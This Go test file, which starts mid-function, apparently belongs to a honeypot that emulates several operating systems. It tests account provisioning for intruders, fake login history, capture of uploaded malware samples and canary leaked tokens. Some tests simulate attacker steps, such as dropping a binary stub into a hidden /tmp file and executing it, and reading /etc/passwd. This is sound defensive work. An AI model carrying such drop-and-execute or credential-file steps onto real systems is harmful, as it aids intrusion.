		})
	}
}

func verifyPersonaLoginsAndDynamicUser(
	t *testing.T,
	name string,
	build func() (env.Persona, error),
	builtinUsers []string,
	wantDynHome, wantPasswd, wantPasswdSub string,
	verifyWinNet, verifyVMSLog bool,
) {
	t.Helper()
	p, err := build()
	if err != nil {
		t.Fatalf("build %s: %v", name, err)
	}
	// 1. Verify built-in guessable accounts exist and are interactive.
	for _, u := range builtinUsers {
		usr, ok := p.LookupPersonaUser(u)
		if !ok || !env.IsInteractiveUser(usr) {
			t.Errorf("%s: expected built-in interactive user %q (ok=%t, usr=%+v)", name, u, ok, usr)
		}
	}
	// 2. Verify an arbitrary dynamically authenticated user ("claude") is
	// provisioned cleanly into the per-IP overlay user database and home dir.
	over := vfs.NewOverlay(nil)
	usr, known := p.LookupPersonaUser("claude")
	if known {
		t.Fatalf("%s: expected claude not to be pre-existing", name)
	}
	provUsr, home := ensureSessionAccount(p.Info().Base, over, p, usr, known)
	if home != wantDynHome {
		t.Errorf("%s: dynamic home = %q, want %q", name, home, wantDynHome)
	}
	fsys := &vfs.FS{Base: p.Info().Base, Over: over, User: provUsr.Name, Group: provUsr.Group}
	if st, statErr := fsys.Stat(home); statErr != nil || !st.Mode.IsDir() {
		t.Errorf("%s: home %q not created as dir (err=%v)", name, home, statErr)
	}
	if wantPasswd != "" {
		raw, readErr := fsys.ReadFile(wantPasswd)
		if readErr != nil || !strings.Contains(string(raw), wantPasswdSub) {
			t.Errorf("%s: %s missing %q (err=%v)", name, wantPasswd, wantPasswdSub, readErr)
		}
		if wantPasswd == "/etc/passwd" {
			info, idOK := shell.ResolveIDFromFS(fsys, "claude")
			if !idOK || info.User != "claude" || info.UID < 1000 {
				t.Errorf("%s: ResolveIDFromFS(claude) = (%+v, %t)", name, info, idOK)
			}
		}
	}
	if verifyWinNet {
		runner, ok := p.(env.ShellRunner)
		if !ok {
			t.Fatalf("windows11 does not implement env.ShellRunner")
		}
		var out bytes.Buffer
		if code := runner.RunExec(t.Context(), env.ExecRequest{
			FS: fsys, Home: home, Cmd: "net user", Stdout: &out, Stderr: &bytes.Buffer{},
		}); code != 0 || !strings.Contains(out.String(), "claude") {
			t.Errorf("windows11 net user = (code=%d, %q), want claude", code, out.String())
		}
	}
	if verifyVMSLog {
		runner, ok := p.(env.ShellRunner)
		if !ok {
			t.Fatalf("openvms does not implement env.ShellRunner")
		}
		var out bytes.Buffer
		if code := runner.RunExec(t.Context(), env.ExecRequest{
			FS: fsys, Home: home, Cmd: "SHOW LOGICAL SYS$LOGIN", Stdout: &out, Stderr: &bytes.Buffer{},
		}); code != 0 || !strings.Contains(out.String(), "DSA0:[USERS.CLAUDE]") {
			t.Errorf("openvms SHOW LOGICAL SYS$LOGIN = (code=%d, %q), want DSA0:[USERS.CLAUDE]", code, out.String())
		}
	}
	// 3. Re-provisioning on a second session from the same IP is idempotent.
	provUsr2, home2 := ensureSessionAccount(p.Info().Base, over, p, usr, known)
	if home2 != home || provUsr2.UID != provUsr.UID {
		t.Errorf("%s: second provision mismatch: (%+v, %q) vs (%+v, %q)", name, provUsr2, home2, provUsr, home)
	}
}

func TestAccountProvisioningDoesNotCaptureSamplesAndUpdatesLastLogin(t *testing.T) {
	ctx := t.Context()
	st, err := store.Open(ctx, "")
	if err != nil {
		t.Fatalf("open store: %v", err)
	}
	t.Cleanup(func() {
		if err := st.Close(); err != nil {
			t.Errorf("close store: %v", err)
		}
	})

	ubEnv, err := ubuntuamd64.New(map[string]*vfs.Node{
		"/": {Mode: fs.ModeDir | 0o755, Owner: "root", Group: "root"},
	}, ubuntuamd64.Config{})
	if err != nil {
		t.Fatalf("init ubuntu: %v", err)
	}

	var sampleWrites []string
	h := New(Config{
		Store: st,
		Env:   ubEnv,
		OnSample: func(p, _ string, _, _ []byte) {
			sampleWrites = append(sampleWrites, p)
		},
	})

	const remoteIP = "72.167.49.132"
	ov := h.overlayForEnv(ctx, remoteIP, ubEnv)
	usr, known := ubEnv.LookupPersonaUser("enable")
	if known {
		t.Fatalf("expected enable not to be a built-in user")
	}

	// First login dynamically provisions /etc/passwd, /etc/group, /etc/shadow, and home dotfiles without triggering sample capture.
	prov1, home1 := ensureSessionAccount(ubEnv.Base, ov, ubEnv, usr, known)
	if len(sampleWrites) != 0 {
		t.Fatalf("ensureSessionAccount triggered sample writes: %v", sampleWrites)
	}
	histFS := &vfs.FS{Base: ubEnv.Base, Over: ov, User: prov1.Name, Group: prov1.Group}
	if hist, err := histFS.ReadFile(home1 + "/.bash_history"); err != nil || strings.Count(string(hist), "\n") < 20 {
		t.Fatalf("expected lived-in ~/.bash_history for %s: err=%v lines=%d", prov1.Name, err, strings.Count(string(hist), "\n"))
	}

	// Simulate login #1 running "sh" and completing (clearing activeCmd).
	h.setActiveCmd("sess-1", "sh")
	h.clearActiveCmd("sess-1")

	// Login #2 re-runs ensureSessionAccount (reading /etc/passwd and /etc/group from overlay)
	// and also reads /etc/passwd during an active command; neither should record sample refs.
	prov2, home2 := ensureSessionAccount(ubEnv.Base, ov, ubEnv, usr, known)
	if prov2.UID != prov1.UID || home2 != home1 {
		t.Fatalf("re-provision mismatch: (%+v, %q) vs (%+v, %q)", prov2, home2, prov1, home1)
	}
	h.setActiveCmd("sess-2", "id")
	userFS := &vfs.FS{Base: ubEnv.Base, Over: ov, User: prov2.Name, Group: prov2.Group}
	h.bindSessionSampleHooks(ctx, userFS, &store.Session{SID: "sess-2", RemoteIP: remoteIP})
	if _, err := userFS.ReadFile("/etc/passwd"); err != nil {
		t.Fatalf("read /etc/passwd: %v", err)
	}
	h.clearActiveCmd("sess-2")

	for _, sid := range []string{"", "sess-1", "sess-2"} {
		refs, err := st.ListSampleRefsBySession(ctx, sid)
		if err != nil {
			t.Fatalf("ListSampleRefsBySession(%q): %v", sid, err)
		}
		if len(refs) != 0 {
			t.Errorf("unexpected sample refs for sid=%q: %+v", sid, refs)
		}
	}

	// First login banner shows synthetic Last login; second login from same IP reflects the first login's IP.
	b1 := renderLoginBanner(ubEnv, userFS, home1, true, false, remoteIP)
	if !strings.Contains(b1, "from 10.32.4.2") {
		t.Errorf("first banner missing synthetic jump IP:\n%s", b1)
	}
	b2 := renderLoginBanner(ubEnv, userFS, home2, true, false, remoteIP)
	if !strings.Contains(b2, "from "+remoteIP) {
		t.Errorf("second banner should show prior login IP %s:\n%s", remoteIP, b2)
	}
}

func TestHTTPArtifactTriggersOnSample(t *testing.T) {
	ctx := t.Context()
	st, err := store.Open(ctx, "")
	if err != nil {
		t.Fatalf("store.Open: %v", err)
	}
	t.Cleanup(func() { _ = st.Close() })
	ubEnv, err := ubuntuamd64.New(nil, ubuntuamd64.Config{})
	if err != nil {
		t.Fatalf("ubuntuamd64.New: %v", err)
	}
	var gotPath string
	var gotSize int
	h := New(Config{
		Store: st,
		Env:   ubEnv,
		OnSample: func(samplePath, _ string, _, data []byte) {
			gotPath = samplePath
			gotSize = len(data)
		},
	})
	payload := []byte("0123456789abcdef0123456789abcdef-http-upload-payload")
	h.Exec(ctx, &ExecRequest{
		RemoteAddr:    "198.51.100.55:44444",
		User:          "www-data",
		AuthMethod:    "https/upload",
		HTTPArtifacts: []HTTPArtifact{{Name: "upload", Data: payload}},
	})
	if gotPath != "upload" || gotSize != len(payload) {
		t.Errorf("OnSample for HTTP artifact = (%q, %d), want (upload, %d)", gotPath, gotSize, len(payload))
	}
}

func TestRepetitiveSWRPCArtifactsAreSuppressed(t *testing.T) {
	ctx := t.Context()
	st, err := store.Open(ctx, "")
	if err != nil {
		t.Fatalf("store.Open: %v", err)
	}
	t.Cleanup(func() { _ = st.Close() })
	ubEnv, err := ubuntuamd64.New(nil, ubuntuamd64.Config{})
	if err != nil {
		t.Fatalf("ubuntuamd64.New: %v", err)
	}

	tests := []struct {
		name string
		size int
		drop bool
	}{
		{"_sw_rpc.js", minSuppressedSWRPCBytes - 1, false},
		{"_sw_rpc", minSuppressedSWRPCBytes, true},
		{"_SW_RPC.js", 25 << 10, true},
		{"_sw_rpc-embedded.py", maxSuppressedSWRPCBytes, true},
		{"_sw_rpc.js", maxSuppressedSWRPCBytes + 1, false},
		{"ordinary.js", 25 << 10, false},
	}
	for i, tt := range tests {
		calls := 0
		h := New(Config{
			Store: st,
			Env:   ubEnv,
			OnSample: func(string, string, []byte, []byte) {
				calls++
			},
		})
		res := h.Exec(ctx, &ExecRequest{
			RemoteAddr: "198.51.100.55:44444", User: "www-data", AuthMethod: "https/upload",
			HTTPArtifacts: []HTTPArtifact{{Name: tt.name, Data: bytes.Repeat([]byte{byte(i + 1)}, tt.size)}},
		})
		refs, refErr := st.ListSampleRefsBySession(ctx, res.SID)
		if refErr != nil {
			t.Fatalf("ListSampleRefsBySession(%q): %v", res.SID, refErr)
		}
		want := 1
		if tt.drop {
			want = 0
		}
		if calls != want || len(refs) != want {
			t.Errorf("%s size=%d: OnSample calls=%d refs=%d, want %d", tt.name, tt.size, calls, len(refs), want)
		}
	}
}

func TestExecUploadedELFRecordsSingleSampleRead(t *testing.T) {
	ctx := t.Context()
	st, err := store.Open(ctx, "")
	if err != nil {
		t.Fatalf("store.Open: %v", err)
	}
	t.Cleanup(func() { _ = st.Close() }) //nolint:errcheck // in-memory store
	ubEnv, err := ubuntuamd64.New(nil, ubuntuamd64.Config{})
	if err != nil {
		t.Fatalf("ubuntuamd64.New: %v", err)
	}
	h := New(Config{Store: st, Env: ubEnv})

	// Minimal 64-byte x86_64 ELF header so CheckELF accepts it on ubuntu-amd64.
	elf := make([]byte, 64)
	copy(elf[:4], "\x7fELF")
	elf[4] = 2   // ELFCLASS64
	elf[5] = 1   // ELFDATA2LSB
	elf[6] = 1   // EV_CURRENT
	elf[16] = 2  // ET_EXEC
	elf[18] = 62 // EM_X86_64

	const addr = "198.51.100.56:44444"
	if err := h.WriteOverlayFile(ctx, addr, "root", "/tmp/.drop", elf, 0o755); err != nil {
		t.Fatalf("WriteOverlayFile: %v", err)
	}
	res := h.Exec(ctx, &ExecRequest{
		RemoteAddr: addr,
		User:       "root",
		AuthMethod: "http/unrouted-injection",
		Cmd:        "/tmp/.drop",
	})
	refs, err := st.ListSampleRefsBySession(ctx, res.SID)
	if err != nil {
		t.Fatalf("ListSampleRefsBySession: %v", err)
	}
	var reads int
	for _, ref := range refs {
		if ref.Op == "read" && ref.Path == "/tmp/.drop" {
			reads++
		}
	}
	if reads != 1 {
		t.Fatalf("read sample refs for /tmp/.drop = %d, want 1 (all refs: %+v)", reads, refs)
	}
}

// TestLeakedTokensAcceptedFirst checks that a leaked credential logs in on
// first use from any address, ahead of the reject-first policy and pinning,
// on SSH and on other services.
func TestLeakedTokensAcceptedFirst(t *testing.T) {
	ctx := t.Context()
	st, err := store.Open(ctx, "")
	if err != nil {
		t.Fatal(err)
	}
	defer st.Close() //nolint:errcheck // in-memory store
	h := New(Config{Store: st, AuthRejectFirst: 2})
	tok := leak.Token("198.51.100.20", leak.KindEnv, time.Now())
	if ok, reason := h.shouldAcceptSecret(ctx, "203.0.113.5", "deploy", tok); !ok || !strings.Contains(reason, "198.51.100.20") {
		t.Errorf("SSH token = (%t, %q)", ok, reason)
	}
	if !h.CheckPassword(ctx, "pgsql/password", "203.0.113.6:5000", "psql", "postgres", tok, true) {
		t.Error("PostgreSQL refused a leaked token")
	}
	if ok, _ := h.shouldAcceptSecret(ctx, "203.0.113.7", "deploy", tok[:len(tok)-1]+"0"); ok {
		t.Error("a damaged token was accepted on first try")
	}
}

// TestPasswordChangeFollowsCaseFoldedAccount checks that a password changed
// in a session is enforced at the next login when the persona folds login
// names: the shell runs as SYSTEM and reports the change under that name,
// while the client keeps logging in as "system".
func TestPasswordChangeFollowsCaseFoldedAccount(t *testing.T) {
	ctx := t.Context()
	vms, err := openvms.New(nil, openvms.Config{})
	if err != nil {
		t.Fatal(err)
	}
	h := New(Config{Env: vms})
	const ip = "198.51.100.7"
	if ok, reason := h.checkOrClaimCred(ctx, ip, "system", "password", "manager"); !ok {
		t.Fatalf("first login rejected: %s", reason)
	}
	ov := h.overlayFor(ctx, ip)
	if match, known := ov.CheckPassword("SYSTEM", "manager"); !match || !known {
		t.Errorf("CheckPassword(SYSTEM, login password) = (%t, %t), want (true, true)", match, known)
	}
	ov.NotifyPasswordChange("SYSTEM", "N3wSecret")
	if match, known := ov.CheckPassword("SYSTEM", "N3wSecret"); !match || !known {
		t.Errorf("CheckPassword(SYSTEM, new password) = (%t, %t), want (true, true)", match, known)
	}
	if ok, reason := h.shouldAcceptSecret(ctx, ip, "system", "N3wSecret"); !ok {
		t.Errorf("login with the changed password rejected: %s", reason)
	}
	if ok, _ := h.shouldAcceptSecret(ctx, ip, "system", "manager"); ok {
		t.Error("login with the old password accepted after it was changed")
	}
}

// TestServiceAccountsRefused checks that accounts the persona's own password
// database locks, or whose shell is nologin, take no password, as on the real
// system, while its login accounts and unknown names still do.
func TestServiceAccountsRefused(t *testing.T) {
	ctx := t.Context()
	obsd, err := openbsdarm64.New(nil, openbsdarm64.Config{})
	if err != nil {
		t.Fatal(err)
	}
	ult, err := ultrix.New(nil, ultrix.Config{})
	if err != nil {
		t.Fatal(err)
	}
	for _, tc := range []struct {
		persona env.Persona
		user    string
		want    bool
	}{
		{obsd, "daemon", false},  // /sbin/nologin, *
		{obsd, "nobody", false},  // /sbin/nologin
		{obsd, "admin", true},    // master.passwd hash
		{obsd, "root", true},     // the superuser
		{obsd, "usradmin", true}, // unknown: left to the auth policy
		{ult, "daemon", false},   // * in /etc/passwd, default /bin/sh
		{ult, "operator", false}, // * in /etc/passwd, /bin/sh
		{ult, "uucp", false},     // uucico
		{ult, "ops", true},       // DES hash in /etc/passwd
	} {
		h := New(Config{Env: tc.persona, AuthBehavior: AuthFirst})
		ok, reason := h.shouldAcceptSecret(ctx, "198.51.100.9", tc.user, "hunter2")
		if ok != tc.want {
			t.Errorf("%s %s: accepted=%t (%s), want %t", tc.persona.Info().Name, tc.user, ok, reason, tc.want)
		}
	}
}
